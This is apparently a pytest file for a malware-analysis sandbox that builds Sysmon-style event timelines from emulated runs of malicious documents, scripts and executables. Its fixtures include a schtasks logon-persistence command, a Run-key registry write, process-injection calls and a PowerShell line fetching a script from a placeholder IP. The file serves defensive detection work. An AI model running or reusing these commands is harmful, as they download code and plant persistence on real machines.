"""Dynamic timeline: what a run did, in order, as the Sysmon / Windows events it stands for (no event log in the
sandbox: built from the trace), shown in the trace and exported as JSON lines with Sysmon's field names."""

from __future__ import annotations

import json
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_evaluators import VBS, _sample  # noqa: E402
from test_dynamic_scripts import _run, env  # noqa: E402,F401

from docutracex.dynamic import timeline  # noqa: E402

RUN = "HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run"


def test_from_an_emulated_pe_trace() -> None:
    t = {"processes": [{"op": "process_create", "i": 7, "path": "C:\\Windows\\System32\\cmd.exe",
                        "command_line": "schtasks /create /tn Factura /tr C:\\Users\\Public\\f.exe /sc onlogon"},
                       {"op": "thread_inject", "i": 9, "pid": 4242}],
         "files": [{"op": "file_write", "i": 3, "path": "C:\\Users\\Public\\f.exe", "size": 512},
                   {"op": "file_open", "i": 2, "path": "C:\\x"}],
         "registry": [{"op": "reg_write_value", "i": 5, "path": RUN, "value_name": "Factura", "data": "f.exe"}],
         "network": [{"op": "net_dns", "i": 1, "query": "cdn-update.example.net"},
                     {"op": "net_http", "i": 2, "server": "cdn-update.example.net", "port": 443}],
         "modules": [{"op": "module_load", "i": 0, "path": "C:\\Windows\\System32\\wininet.dll"}],
         "calls": [{"i": 8, "api": "kernel32.WriteProcessMemory", "args": ["0x1", "0x2"]}]}
    tl = timeline.build(t)
    assert [e["EventID"] for e in tl] == [7, 22, 3, 11, 13, 1, 4698, 10, 8]
    assert [e["Sequence"] for e in tl] == list(range(1, 10))
    reg = next(e for e in tl if e["EventID"] == 13)
    assert reg["TargetObject"] == RUN + "\\Factura" and reg["Tags"] == ["persistence"]
    assert next(e for e in tl if e["EventID"] == 1)["Tags"] == ["persistence"]
    lines = timeline.jsonl(tl, "r1", "2026-12-15T22:00:00Z", "speakeasy").splitlines()
    first = json.loads(lines[0])
    assert len(lines) == 9 and first["TimeIsSimulated"] is True and first["RunId"] == "r1"
    assert first["ImageLoaded"].endswith("wininet.dll")


def test_a_vbscript_run_has_its_timeline(env) -> None:  # noqa: F811
    _r, t = _run(env, VBS, "factura.vbs")
    ids = [e["EventID"] for e in t["timeline"]]
    assert 13 in ids and 3 in ids and 1 in ids
    assert ids.index(13) < ids.index(3) < ids.index(1)          # RegWrite, then the GET, then the Run: as written


def test_office_macro_payload_in_the_timeline(env) -> None:  # noqa: F811
    _r, t = _run(env, _sample("word/sample_docvar_chunks.docm"), "sample_docvar_chunks.docm")
    assert any(e["EventID"] == 11 and e["TargetFilename"].lower().endswith("factura_2026-0187.exe") for e in t["timeline"])


def test_timeline_endpoint(monkeypatch) -> None:
    from fastapi import FastAPI
    from fastapi.testclient import TestClient

    from docutracex.api import dynamic_api
    tr = {"tool": "evaluator", "processes": [{"op": "process_create", "i": 0, "command_line": "cmd /c start factura.exe"}]}
    monkeypatch.setattr(dynamic_api.queue, "traces", lambda paths: [("r1", dict(tr))])
    monkeypatch.setattr(dynamic_api, "_need_enabled", lambda: None)
    app = FastAPI()
    app.include_router(dynamic_api.router)
    c = TestClient(app)
    prefix = dynamic_api.router.prefix
    r = c.get(f"{prefix}/runs/case1/r1/timeline.jsonl")
    assert r.status_code == 200 and "attachment" in r.headers["content-disposition"]
    rec = json.loads(r.text.splitlines()[0])
    assert rec["EventID"] == 1 and rec["CommandLine"] == "cmd /c start factura.exe" and rec["Tool"] == "evaluator"
    assert c.get(f"{prefix}/runs/case1/r1/trace").json()["timeline"][0]["EventID"] == 1   # an old trace gets one


def test_jsonl_carries_the_sample_and_script_text() -> None:
    ev = timeline.build({"processes": [{"op": "process_create", "i": 1, "command_line": "cmd /c start factura.exe"}],
                         "dumps": [{"name": "1a2b3c4d_stage.ps1", "source": "code the script builds and runs"}]})
    out = [json.loads(x) for x in timeline.jsonl(ev, "r1", "", "evaluator", image="factura.vbs",
                                                 scripts={"1a2b3c4d_stage.ps1": "iwr http://198.51.100.23/a.ps1"}).splitlines()]
    assert all(r["Image"] == "factura.vbs" for r in out)
    assert next(r for r in out if r["EventID"] == 4104)["ScriptBlockText"] == "iwr http://198.51.100.23/a.ps1"


def test_own_memory_is_not_injection_and_temp_shows_as_windows() -> None:
    """VirtualAllocEx / WriteProcessMemory on the current process (-1) are not Sysmon 10; the sandbox's temp
    folder is shown as %TEMP%\\ for the Windows-modelled tools."""
    from docutracex.dynamic import trace
    ev = [{"api": "kernel32.VirtualAllocEx", "args": ["0xffffffffffffffff", "0x0", "0x1000"], "cat": "memory"},
          {"api": "kernel32.WriteProcessMemory", "args": ["self", "0x5ac4", "45 bytes"], "cat": "process"},
          {"api": "kernel32.WriteProcessMemory", "args": ["0x1a4", "0x5ac4", "45 bytes"], "cat": "process"},
          {"api": "java.io.FileOutputStream", "args": ["/tmp/dtx-xe9hz49w/factura_2026-0187.txt"], "cat": "file",
           "op": "file_write", "path": "/tmp/dtx-xe9hz49w/factura_2026-0187.txt"}]
    t = trace.build({"tool": "java", "report": ev}, Path("/nonexistent"))
    tl = timeline.build(t, "factura.jar")
    assert [e["Arguments"].split(",")[0] for e in tl if e["EventID"] == 10] == ["0x1a4"]
    assert t["files"][0]["path"] == "%TEMP%\\factura_2026-0187.txt"
    assert any(e["EventID"] == 11 and e["TargetFilename"] == "%TEMP%\\factura_2026-0187.txt" for e in tl)
